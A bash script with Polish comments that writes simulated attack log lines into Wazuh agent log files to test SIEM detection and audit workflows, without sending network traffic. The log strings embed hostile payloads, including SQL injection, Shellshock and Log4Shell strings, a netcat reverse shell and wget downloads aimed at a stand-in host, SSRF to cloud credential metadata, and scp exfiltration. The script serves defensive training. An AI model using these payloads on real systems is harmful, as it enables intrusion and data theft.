#!/usr/bin/env bash
# SYMULACJA incydentów: dopisuje do logów agentów Wazuha wiersze takie, jakie zapisałyby sshd, sudo, serwer WWW itd. przy ataku.
# Nie generuje żadnego ruchu sieciowego i niczego nie atakuje: to tylko tekst w plikach w katalogu logi/. Adresy "napastników" to adresy
# dokumentacyjne (203.0.113.0/24, 198.51.100.0/24), a wewnętrzny 192.0.2.10 to "przejęty" serwer WWW.
# Uruchom bez sudo:   ./symulacja.sh <scenariusz>      Lista: ./symulacja.sh lista
#   Scenariusze podstawowe:  ssh, web, sudo, ruch-boczny
#   Dodatkowe (web01):  wp-brute, shellshock-log4j, web-500, cmd-injection, skan-ssh, su-brute, sudo-nieuprawniony, cron-trwalosc, konta, iptables-skan
#   Dodatkowe (db01):   spray-db, root-ssh
#   Pozostałe serwery:  app01: api-brute, ssrf   mail01: mail-brute, mail-relay, mail-spam   bastion01: bastion   bastion01+db01: pivot   ws01: insider, ws-ekran
#   wszystkie    wszystkie po kolei z przerwą (domyślnie 60 s, zmiana: PRZERWA=20 ./symulacja.sh wszystkie); "wszystko" = tylko 4 podstawowe
# Po scenariuszu odczekaj ok. minutę i otwórz w aplikacji „Nowy audyt” → „Z SIEM” (zakres czasu i host ułatwiają rozdzielenie incydentów).
set -euo pipefail
cd "$(dirname "${BASH_SOURCE[0]}")"
WEB=ofiara-web01; DB=ofiara-db01; APP=ofiara-app01; MAIL=ofiara-mail01; BAS=ofiara-bastion01; WS=ofiara-ws01
r() { echo $((RANDOM % 900 + 1000)); }
p() { echo $((40000 + RANDOM % 20000)); }
sys() { # sys <plik> <host> <treść>: wiersz w formacie syslog z bieżącym czasem
  [ -f "$1" ] || { echo "Brak $1 (uruchom najpierw kontenery)"; exit 1; }
  printf '%s %s %s\n' "$(LC_ALL=C date '+%b %e %H:%M:%S')" "$2" "$3" >> "$1"; }
wwwp() { # wwwp <plik> <ip> <metoda> <ścieżka> <kod> <rozmiar> <user-agent>: wiersz w formacie apache access_log w podanym pliku
  printf '%s - - [%s] "%s %s HTTP/1.1" %s %s "-" "%s"\n' "$2" "$(LC_ALL=C date -u '+%d/%b/%Y:%H:%M:%S +0000')" "$3" "$4" "$5" "$6" "$7" >> "$1"; }
www() { wwwp logi/access_log "$@"; }   # serwer WWW (web01)

sc_ssh() {
  echo "[ssh] próby zgadywania haseł..."
  for u in admin test oracle ubuntu postgres guest ftp git; do
    sys logi/secure $WEB "sshd[$(r)]: Invalid user $u from 203.0.113.50 port $(p)"
    sys logi/secure $WEB "sshd[$(r)]: Failed password for invalid user $u from 203.0.113.50 port $(p) ssh2"; sleep 0.4
  done
  for i in 1 2 3 4 5 6 7 8 9 10; do sys logi/secure $WEB "sshd[$(r)]: Failed password for root from 203.0.113.50 port $(p) ssh2"; sleep 0.4; done
  echo "[ssh] udane logowanie, sudo, nowe konto..."; sleep 2
  sys logi/secure $WEB "sshd[2950]: Accepted password for deploy from 203.0.113.50 port 52011 ssh2"
  sys logi/secure $WEB "sshd[2950]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)"; sleep 2
  sys logi/secure $WEB "sudo[3012]:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash"
  sys logi/secure $WEB "sudo[3012]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1001)"; sleep 2
  sys logi/secure $WEB "useradd[3099]: new group: name=svc_backup, GID=1002"
  sys logi/secure $WEB "useradd[3099]: new user: name=svc_backup, UID=1002, GID=1002, home=/home/svc_backup, shell=/bin/bash, from=/dev/pts/0"
  sys logi/secure $WEB "usermod[3105]: add 'svc_backup' to group 'wheel'"
}

sc_web() {
  local IP=198.51.100.77 UA_SKAN="Mozilla/5.00 (Nikto/2.1.6)" UA_SQL="sqlmap/1.7.2#stable (https://sqlmap.org)" UA="Mozilla/5.0 (X11; Linux x86_64)"
  echo "[web] skanowanie serwera (wiele błędów 400/403/404)..."
  for s in /admin /phpmyadmin /wp-login.php /.env /backup.zip /config.php /server-status /.git/config /cgi-bin/test.cgi /manager/html; do
    www $IP GET $s 404 196 "$UA_SKAN"; sleep 0.2
  done
  for i in $(seq 1 18); do www $IP GET "/%$i" 400 226 "$UA_SKAN"; sleep 0.15; done
  echo "[web] SQL injection (sqlmap)..."; sleep 1
  www $IP GET "/products.php?id=1%27%20OR%20%271%27=%271" 200 5123 "$UA_SQL"
  www $IP GET "/products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users--" 200 8841 "$UA_SQL"
  www $IP GET "/products.php?id=1;SELECT%20SLEEP(5)--" 200 5123 "$UA_SQL"
  www $IP GET "/search.php?q=%27%20UNION%20SELECT%201,2,table_name%20FROM%20information_schema.tables--" 200 7410 "$UA_SQL"
  echo "[web] XSS i przechodzenie katalogów..."; sleep 1
  www $IP GET "/search.php?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E" 200 3320 "$UA"
  www $IP GET "/index.php?page=../../../../etc/passwd" 200 1894 "$UA"
  www $IP GET "/download.php?file=../../../../etc/shadow" 403 289 "$UA"
  echo "[web] wgranie i użycie web shella..."; sleep 1
  www $IP POST "/upload.php" 200 412 "$UA"
  www $IP GET "/uploads/cmd.php?c=id" 200 54 "$UA"
  www $IP GET "/uploads/cmd.php?c=cat%20/etc/passwd" 200 1894 "$UA"
  www $IP GET "/uploads/cmd.php?c=wget%20http://203.0.113.9/payload.sh" 200 87 "$UA"
}

sc_sudo() {
  echo "[sudo] pracownik na db01 próbuje uzyskać uprawnienia roota..."
  sys logi/secure-db01 $DB "sshd[1180]: Accepted publickey for jan.kowalski from 192.0.2.44 port 50122 ssh2: RSA SHA256:Zk3rExampleFingerprintOnly"
  sys logi/secure-db01 $DB "sshd[1180]: pam_unix(sshd:session): session opened for user jan.kowalski(uid=1003) by (uid=0)"; sleep 2
  for i in 1 2 3; do sys logi/secure-db01 $DB "sudo[1250]: pam_unix(sudo:auth): authentication failure; logname=jan.kowalski uid=1003 euid=0 tty=/dev/pts/1 ruser=jan.kowalski rhost=  user=jan.kowalski"; sleep 0.5; done
  sys logi/secure-db01 $DB "sudo[1250]: jan.kowalski : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/home/jan.kowalski ; USER=root ; COMMAND=/bin/bash"; sleep 2
  sys logi/secure-db01 $DB "sudo[1262]: jan.kowalski : TTY=pts/1 ; PWD=/home/jan.kowalski ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow"
  sys logi/secure-db01 $DB "sudo[1262]: pam_unix(sudo:session): session opened for user root(uid=0) by jan.kowalski(uid=1003)"; sleep 2
  sys logi/secure-db01 $DB "passwd[1271]: pam_unix(passwd:chauthtok): password changed for root"
}

sc_boczny() {
  echo "[ruch-boczny] logowanie na db01 z przejętego web01 kontem svc_backup..."
  sys logi/secure-db01 $DB "sshd[2210]: Accepted publickey for svc_backup from 192.0.2.10 port 43188 ssh2: RSA SHA256:Ab12ExampleFingerprintOnly"
  sys logi/secure-db01 $DB "sshd[2210]: pam_unix(sshd:session): session opened for user svc_backup(uid=1002) by (uid=0)"; sleep 2
  sys logi/secure-db01 $DB "sudo[2255]: svc_backup : TTY=pts/0 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/mysqldump --all-databases --single-transaction"
  sys logi/secure-db01 $DB "sudo[2255]: pam_unix(sudo:session): session opened for user root(uid=0) by svc_backup(uid=1002)"; sleep 2
  sys logi/secure-db01 $DB "sudo[2260]: svc_backup : TTY=pts/0 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/.cache.tgz /var/lib/mysql-dump"
  sys logi/secure-db01 $DB "sudo[2260]: pam_unix(sudo:session): session opened for user root(uid=0) by svc_backup(uid=1002)"; sleep 2
  echo "[ruch-boczny] zacieranie śladów..."
  sys logi/secure-db01 $DB "sudo[2271]: svc_backup : TTY=pts/0 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/rm -f /var/log/secure /var/log/wtmp"
  sys logi/secure-db01 $DB "sudo[2271]: pam_unix(sudo:session): session opened for user root(uid=0) by svc_backup(uid=1002)"
  sys logi/secure-db01 $DB "sshd[2210]: pam_unix(sshd:session): session closed for user svc_backup"
}


sc_wp() {
  local IP=203.0.113.88 UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/118.0"
  echo "[wp-brute] zgadywanie haseł WordPress (wp-login.php i xmlrpc.php)..."
  for i in $(seq 1 28); do www $IP POST "/wp-login.php" 200 $((5200 + RANDOM % 80)) "$UA"; sleep 0.1; done
  for i in $(seq 1 14); do www $IP POST "/xmlrpc.php" 200 $((410 + RANDOM % 20)) "$UA"; sleep 0.1; done
  www $IP POST "/wp-login.php" 302 0 "$UA"
  www $IP GET "/wp-admin/" 200 18420 "$UA"
  www $IP POST "/wp-admin/admin-ajax.php" 200 91 "$UA"
}
sc_shell() {
  local IP=198.51.100.23
  echo "[shellshock-log4j] ataki Shellshock i Log4Shell..."
  www $IP GET "/cgi-bin/status" 200 120 "() { :;}; /bin/bash -c 'cat /etc/passwd'"
  www $IP GET "/cgi-bin/test.sh" 500 221 "() { :; }; echo; /bin/bash -c 'wget http://203.0.113.9/x -O /tmp/x'"
  www $IP GET "/?x=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.9%3A1389%2Fa%7D" 200 3220 "Mozilla/5.0"
  www $IP GET "/login" 200 2210 '${jndi:ldap://203.0.113.9:1389/Basic/Command/Base64/d2dldA==}'
  www $IP POST "/api/search" 500 188 '${${lower:j}ndi:${lower:l}dap://203.0.113.9/x}'
  www $IP GET "/index.php?id=%24%7Bjndi%3Armi%3A%2F%2F203.0.113.9%2Fx%7D" 200 3220 "curl/7.68.0"
}
sc_500() {
  local IP=198.51.100.31 UA="Mozilla/5.0 (X11; Linux x86_64)"
  echo "[web-500] wstrzyknięcia wywołujące błędy serwera (500)..."
  for p in "/products.php?id=1%27" "/products.php?id=1%22" "/search.php?q=%27%29" "/item.php?id=1%20AND%201=CONVERT(int,@@version)" "/news.php?id=-1%27%20UNION%20ALL%20SELECT%20NULL--"; do
    for i in 1 2 3; do www $IP GET "$p" 500 $((180 + RANDOM % 30)) "$UA"; sleep 0.15; done
  done
  www $IP GET "/admin/export.php?table=users" 200 49211 "$UA"
}
sc_cmd() {
  local IP=198.51.100.44 UA="python-requests/2.28.1"
  echo "[cmd-injection] wstrzykiwanie poleceń przez parametry..."
  www $IP GET "/ping.php?host=127.0.0.1%3Bcat%20/etc/passwd" 200 1894 "$UA"
  www $IP GET "/ping.php?host=127.0.0.1%7Cnc%20203.0.113.9%204444%20-e%20/bin/sh" 200 0 "$UA"
  www $IP GET "/ping.php?host=%60id%60" 200 61 "$UA"
  www $IP GET "/ping.php?host=%24%28whoami%29" 200 12 "$UA"
  www $IP GET "/cgi-bin/..%2f..%2f..%2f..%2fbin/sh" 200 0 "$UA"
  www $IP GET "/download.php?file=....//....//....//etc/passwd" 200 1894 "$UA"
  www $IP GET "/index.php?page=php://filter/convert.base64-encode/resource=config.php" 200 2800 "$UA"
}
sc_skan_ssh() {
  echo "[skan-ssh] skanowanie portu SSH (błędy protokołu)..."
  local IP=198.51.100.9
  for i in 1 2 3 4 5 6; do
    sys logi/secure $WEB "sshd[$(r)]: Did not receive identification string from $IP port $(p)"; sleep 0.3
    sys logi/secure $WEB "sshd[$(r)]: Bad protocol version identification 'GET / HTTP/1.1' from $IP port $(p)"; sleep 0.3
    sys logi/secure $WEB "sshd[$(r)]: Unable to negotiate with $IP port $(p): no matching key exchange method found. Their offer: diffie-hellman-group1-sha1 [preauth]"; sleep 0.3
    sys logi/secure $WEB "sshd[$(r)]: Connection closed by $IP port $(p) [preauth]"; sleep 0.3
  done
}
sc_su() {
  echo "[su-brute] zgadywanie hasła roota przez su, potem sukces..."
  for i in 1 2 3 4; do
    sys logi/secure $WEB "su[4500]: pam_unix(su:auth): authentication failure; logname=deploy uid=1001 euid=0 tty=/dev/pts/0 ruser=deploy rhost=  user=root"
    sys logi/secure $WEB "su[4500]: FAILED su for root by deploy"; sleep 0.5
  done
  sleep 1
  sys logi/secure $WEB "su[4510]: Successful su for root by deploy"
  sys logi/secure $WEB "su[4510]: + /dev/pts/0 deploy:root"
  sys logi/secure $WEB "su[4510]: pam_unix(su:session): session opened for user root(uid=0) by deploy(uid=1001)"
}
sc_sudo_nie() {
  echo "[sudo-nieuprawniony] użytkownik spoza sudoers próbuje uzyskać uprawnienia..."
  for c in /bin/bash "/usr/bin/cat /etc/shadow" "/usr/sbin/useradd -o -u 0 toor" "/usr/bin/vi /etc/sudoers"; do
    sys logi/secure $WEB "sudo[4600]: jan.kowalski : user NOT in sudoers ; TTY=pts/2 ; PWD=/home/jan.kowalski ; USER=root ; COMMAND=$c"; sleep 0.6
  done
}
sc_cron() {
  echo "[cron-trwalosc] modyfikacja crontab..."
  sys logi/secure $WEB "crontab[4700]: (deploy) BEGIN EDIT (deploy)"
  sys logi/secure $WEB "crontab[4700]: (deploy) REPLACE (deploy)"
  sys logi/secure $WEB "crontab[4700]: (deploy) END EDIT (deploy)"; sleep 1
  sys logi/secure $WEB "crontab[4720]: (root) BEGIN EDIT (root)"
  sys logi/secure $WEB "crontab[4720]: (root) REPLACE (root)"
  sys logi/secure $WEB "crontab[4720]: (root) END EDIT (root)"; sleep 1
  sys logi/secure $WEB "CRON[4750]: (root) CMD (/tmp/.cache/update >/dev/null 2>&1)"
  sys logi/secure $WEB "CRON[4751]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"
}
sc_konta() {
  echo "[konta] zakładanie, zmiany i usuwanie kont..."
  sys logi/secure $WEB "groupadd[4800]: group added to /etc/group: name=ops, GID=1010"
  sys logi/secure $WEB "groupadd[4800]: new group: name=ops, GID=1010"
  sys logi/secure $WEB "useradd[4801]: new user: name=helpdesk, UID=1010, GID=1010, home=/home/helpdesk, shell=/bin/bash, from=/dev/pts/0"; sleep 1
  sys logi/secure $WEB "usermod[4805]: add 'helpdesk' to group 'wheel'"
  sys logi/secure $WEB "usermod[4805]: add 'helpdesk' to shadow group 'wheel'"
  sys logi/secure $WEB "passwd[4810]: pam_unix(passwd:chauthtok): password changed for helpdesk"; sleep 1
  sys logi/secure $WEB "usermod[4820]: change user 'deploy' shell from '/bin/bash' to '/sbin/nologin'"
  sys logi/secure $WEB "userdel[4830]: delete user 'svc_old'"
  sys logi/secure $WEB "userdel[4830]: removed group 'svc_old' owned by 'svc_old'"
}
sc_iptables() {
  echo "[iptables-skan] skan portów widoczny w zaporze..."
  local IP=198.51.100.5
  for port in 21 22 23 25 80 110 139 143 443 445 1433 3306 3389 5432 5900 6379 8080 8443 9200 27017; do
    sys logi/secure $WEB "kernel: IN=eth0 OUT= MAC=00:16:3e:5d:1c:2b:00:16:3e:12:34:56:08:00 SRC=$IP DST=192.0.2.10 LEN=44 TOS=0x00 PREC=0x00 TTL=52 ID=$((RANDOM + 1000)) PROTO=TCP SPT=$(p) DPT=$port WINDOW=1024 RES=0x00 SYN URGP=0"; sleep 0.15
  done
}
sc_spray() {
  echo "[spray-db] rozproszone zgadywanie haseł do db01 (jedno hasło, wiele kont, wiele adresów)..."
  for k in 11 12 13 14; do
    for u in postgres mysql oracle backup svc_backup dbadmin; do
      sys logi/secure-db01 $DB "sshd[$(r)]: Failed password for invalid user $u from 198.51.100.$k port $(p) ssh2"; sleep 0.2
    done
  done
  sys logi/secure-db01 $DB "sshd[2410]: Accepted password for svc_backup from 198.51.100.14 port 53811 ssh2"
  sys logi/secure-db01 $DB "sshd[2410]: pam_unix(sshd:session): session opened for user svc_backup(uid=1002) by (uid=0)"
}
sc_root_ssh() {
  echo "[root-ssh] logowanie roota przez SSH z zewnątrz..."
  sys logi/secure-db01 $DB "sshd[2500]: Accepted password for root from 203.0.113.77 port 51111 ssh2"
  sys logi/secure-db01 $DB "sshd[2500]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)"; sleep 2
  sys logi/secure-db01 $DB "sshd[2500]: pam_unix(sshd:session): session closed for user root"
}

sc_api() {
  local F=logi/access_log-app01 IP=198.51.100.61 UA="python-requests/2.31.0"
  echo "[api-brute] zgadywanie haseł w API, przejęcie sesji i wyliczanie cudzych zasobów (IDOR)..."
  for i in $(seq 1 40); do wwwp $F $IP POST "/api/v1/login" 401 112 "$UA"; sleep 0.08; done
  wwwp $F $IP POST "/api/v1/login" 200 482 "$UA"; sleep 1
  wwwp $F $IP GET "/api/v1/users/me" 200 301 "$UA"
  for i in $(seq 1 25); do wwwp $F $IP GET "/api/v1/users/$i" 200 $((280 + RANDOM % 40)) "$UA"; sleep 0.08; done
  wwwp $F $IP GET "/api/v1/admin/export?format=csv" 200 1048576 "$UA"
}
sc_ssrf() {
  local F=logi/access_log-app01 IP=198.51.100.62 UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"
  echo "[ssrf] SSRF, odczyt lokalnych plików, wstrzyknięcie szablonu i XXE..."
  wwwp $F $IP GET "/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F" 200 612 "$UA"
  wwwp $F $IP GET "/fetch?url=file%3A%2F%2F%2Fetc%2Fpasswd" 200 1894 "$UA"
  wwwp $F $IP GET "/fetch?url=http%3A%2F%2F127.0.0.1%3A9200%2F_cat%2Findices" 200 340 "$UA"
  wwwp $F $IP GET "/render?template=%7B%7B7*7%7D%7D" 200 14 "$UA"
  wwwp $F $IP GET "/render?template=%7B%7Bconfig.items%28%29%7D%7D" 200 2210 "$UA"
  wwwp $F $IP POST "/api/import" 500 188 "$UA"
  wwwp $F $IP GET "/index.php?page=../../../../etc/passwd" 200 1894 "$UA"
}
sc_mail_brute() {
  echo "[mail-brute] zgadywanie haseł do skrzynek (IMAP) i SMTP AUTH..."
  local IP=203.0.113.99
  for u in admin info biuro kontakt faktury sekretariat zarzad ksiegowosc prezes hr; do
    for i in 1 2 3; do
      sys logi/secure-mail01 $MAIL "dovecot[$(r)]: imap-login: Disconnected (auth failed, 1 attempts in 2 secs): user=<$u>, method=PLAIN, rip=$IP, lip=192.0.2.25, TLS, session=<$(r)$i>"; sleep 0.1
    done
  done
  for i in $(seq 1 14); do sys logi/secure-mail01 $MAIL "postfix/smtpd[$(r)]: warning: unknown[$IP]: SASL LOGIN authentication failed: UGFzc3dvcmQ6"; sleep 0.1; done
  sleep 1
  sys logi/secure-mail01 $MAIL "dovecot[2210]: imap-login: Login: user=<faktury>, method=PLAIN, rip=$IP, lip=192.0.2.25, mpid=2211, TLS, session=<ok1>"
}
sc_mail_relay() {
  echo "[mail-relay] próby użycia serwera jako otwartego przekaźnika (spam)..."
  local IP=203.0.113.45
  for i in $(seq 1 22); do
    sys logi/secure-mail01 $MAIL "postfix/smtpd[$(r)]: NOQUEUE: reject: RCPT from unknown[$IP]: 554 5.7.1 <ofiara$i@example.org>: Relay access denied; from=<spam@example.net> to=<ofiara$i@example.org> proto=ESMTP helo=<mail.example.net>"; sleep 0.1
  done
  for i in $(seq 1 8); do sys logi/secure-mail01 $MAIL "postfix/smtpd[$(r)]: connect from unknown[$IP]"; sys logi/secure-mail01 $MAIL "postfix/smtpd[$(r)]: lost connection after RCPT from unknown[$IP]"; sleep 0.1; done
}
sc_mail_spam() {
  echo "[mail-spam] przejęta skrzynka rozsyła masowo wiadomości..."
  for i in $(seq 1 45); do
    sys logi/secure-mail01 $MAIL "postfix/smtp[$(r)]: $(printf '%X' $((RANDOM * 7919))): to=<klient$i@example.com>, relay=mx.example.com[203.0.113.20]:25, delay=1.2, delays=0.1/0/0.6/0.5, dsn=2.0.0, status=sent (250 2.0.0 OK)"; sleep 0.05
  done
  sys logi/secure-mail01 $MAIL "postfix/qmgr[1200]: warning: mail queue is growing: 4180 messages from <faktury@example.org>"
}
sc_bastion() {
  echo "[bastion] atak na bastion: zgadywanie haseł, logowanie, sudo..."
  local IP=203.0.113.60
  for i in $(seq 1 12); do sys logi/secure-bastion01 $BAS "sshd[$(r)]: Failed password for root from $IP port $(p) ssh2"; sleep 0.25; done
  for u in admin ops deploy; do sys logi/secure-bastion01 $BAS "sshd[$(r)]: Failed password for invalid user $u from $IP port $(p) ssh2"; sleep 0.25; done
  sleep 1
  sys logi/secure-bastion01 $BAS "sshd[3010]: Accepted password for ops from $IP port 50021 ssh2"
  sys logi/secure-bastion01 $BAS "sshd[3010]: pam_unix(sshd:session): session opened for user ops(uid=1001) by (uid=0)"; sleep 2
  sys logi/secure-bastion01 $BAS "sudo[3040]:      ops : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash"
  sys logi/secure-bastion01 $BAS "sudo[3040]: pam_unix(sudo:session): session opened for user root(uid=0) by ops(uid=1001)"
}
sc_pivot() {
  echo "[pivot] z bastionu na bazę danych kluczem skradzionym użytkownikowi ops..."
  local EXT=203.0.113.60 BASIP=192.0.2.40
  sys logi/secure-bastion01 $BAS "sshd[3100]: Accepted publickey for ops from $EXT port 50210 ssh2: RSA SHA256:Cd34ExampleFingerprintOnly"
  sys logi/secure-bastion01 $BAS "sshd[3100]: pam_unix(sshd:session): session opened for user ops(uid=1001) by (uid=0)"; sleep 2
  sys logi/secure-bastion01 $BAS "sudo[3120]:      ops : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/ssh -i /root/.ssh/id_backup svc_backup@192.0.2.30"
  sys logi/secure-bastion01 $BAS "sudo[3120]: pam_unix(sudo:session): session opened for user root(uid=0) by ops(uid=1001)"; sleep 2
  sys logi/secure-db01 $DB "sshd[3300]: Accepted publickey for svc_backup from $BASIP port 44120 ssh2: RSA SHA256:Ef56ExampleFingerprintOnly"
  sys logi/secure-db01 $DB "sshd[3300]: pam_unix(sshd:session): session opened for user svc_backup(uid=1002) by (uid=0)"; sleep 2
  sys logi/secure-db01 $DB "sudo[3340]: svc_backup : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/mysqldump --all-databases --routines"
  sys logi/secure-db01 $DB "sudo[3340]: pam_unix(sudo:session): session opened for user root(uid=0) by svc_backup(uid=1002)"
  sys logi/secure-db01 $DB "sshd[3300]: pam_unix(sshd:session): session closed for user svc_backup"
}
sc_insider() {
  echo "[insider] pracownik kadr kopiuje dane na nośnik i wysyła na zewnątrz..."
  sys logi/secure-ws01 $WS "gdm-password][$(r)]: pam_unix(gdm-password:session): session opened for user anna.nowak(uid=1005) by (uid=0)"; sleep 2
  sys logi/secure-ws01 $WS "sudo[5100]: anna.nowak : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/mount /dev/sdb1 /mnt/usb"
  sys logi/secure-ws01 $WS "sudo[5100]: pam_unix(sudo:session): session opened for user root(uid=0) by anna.nowak(uid=1005)"; sleep 1
  sys logi/secure-ws01 $WS "sudo[5120]: anna.nowak : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/zip -r /tmp/kadry.zip /srv/hr"
  sys logi/secure-ws01 $WS "sudo[5120]: pam_unix(sudo:session): session opened for user root(uid=0) by anna.nowak(uid=1005)"; sleep 1
  sys logi/secure-ws01 $WS "sudo[5140]: anna.nowak : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/cp /tmp/kadry.zip /mnt/usb/"
  sys logi/secure-ws01 $WS "sudo[5160]: anna.nowak : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/scp /tmp/kadry.zip dump@203.0.113.9:/in/"
  sys logi/secure-ws01 $WS "sudo[5160]: pam_unix(sudo:session): session opened for user root(uid=0) by anna.nowak(uid=1005)"
  sys logi/secure-ws01 $WS "sudo[5180]: anna.nowak : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/shred -u /tmp/kadry.zip"
}
sc_ws_ekran() {
  echo "[ws-ekran] zgadywanie hasła do odblokowania ekranu i logowania lokalnego..."
  for i in $(seq 1 9); do
    sys logi/secure-ws01 $WS "gdm-password][$(r)]: pam_unix(gdm-password:auth): authentication failure; logname= uid=0 euid=0 tty=/dev/tty1 ruser= rhost=  user=anna.nowak"; sleep 0.4
  done
  sleep 1
  sys logi/secure-ws01 $WS "gdm-password][5300]: pam_unix(gdm-password:session): session opened for user anna.nowak(uid=1005) by (uid=0)"
}

WSZYSTKIE="ssh web sudo ruch-boczny wp-brute shellshock-log4j web-500 cmd-injection skan-ssh su-brute sudo-nieuprawniony cron-trwalosc konta iptables-skan spray-db root-ssh api-brute ssrf mail-brute mail-relay mail-spam bastion pivot insider ws-ekran"
uruchom() {
  case "$1" in
    ssh) sc_ssh ;; web) sc_web ;; sudo) sc_sudo ;; ruch-boczny) sc_boczny ;;
    wp-brute) sc_wp ;; shellshock-log4j) sc_shell ;; web-500) sc_500 ;; cmd-injection) sc_cmd ;;
    skan-ssh) sc_skan_ssh ;; su-brute) sc_su ;; sudo-nieuprawniony) sc_sudo_nie ;; cron-trwalosc) sc_cron ;;
    konta) sc_konta ;; iptables-skan) sc_iptables ;; spray-db) sc_spray ;; root-ssh) sc_root_ssh ;;
    api-brute) sc_api ;; ssrf) sc_ssrf ;; mail-brute) sc_mail_brute ;; mail-relay) sc_mail_relay ;; mail-spam) sc_mail_spam ;;
    bastion) sc_bastion ;; pivot) sc_pivot ;; insider) sc_insider ;; ws-ekran) sc_ws_ekran ;;
    *) return 1 ;;
  esac
}
case "${1:-}" in
  lista) echo "Scenariusze: $WSZYSTKIE"; exit 0 ;;
  wszystko)
    for s in ssh web sudo ruch-boczny; do
      uruchom "$s"; [ "$s" = ruch-boczny ] || { echo "(przerwa ${PRZERWA:-120} s, żeby incydenty rozdzielić w czasie)"; sleep "${PRZERWA:-120}"; }
    done ;;
  wszystkie)
    n=0; for s in $WSZYSTKIE; do n=$((n + 1)); echo "== $n. $s ($(date +%H:%M:%S)) =="; uruchom "$s"; [ "$n" -lt "$(echo $WSZYSTKIE | wc -w)" ] && sleep "${PRZERWA:-60}"; done ;;
  "") sed -n '2,11p' "$0" | sed 's/^# \{0,1\}//'; exit 1 ;;
  *) uruchom "$1" || { echo "Nieznany scenariusz: $1 (lista: ./symulacja.sh lista)"; exit 1; } ;;
esac
echo "Gotowe. Wazuh przetworzy wiersze w ciągu kilkudziesięciu sekund."
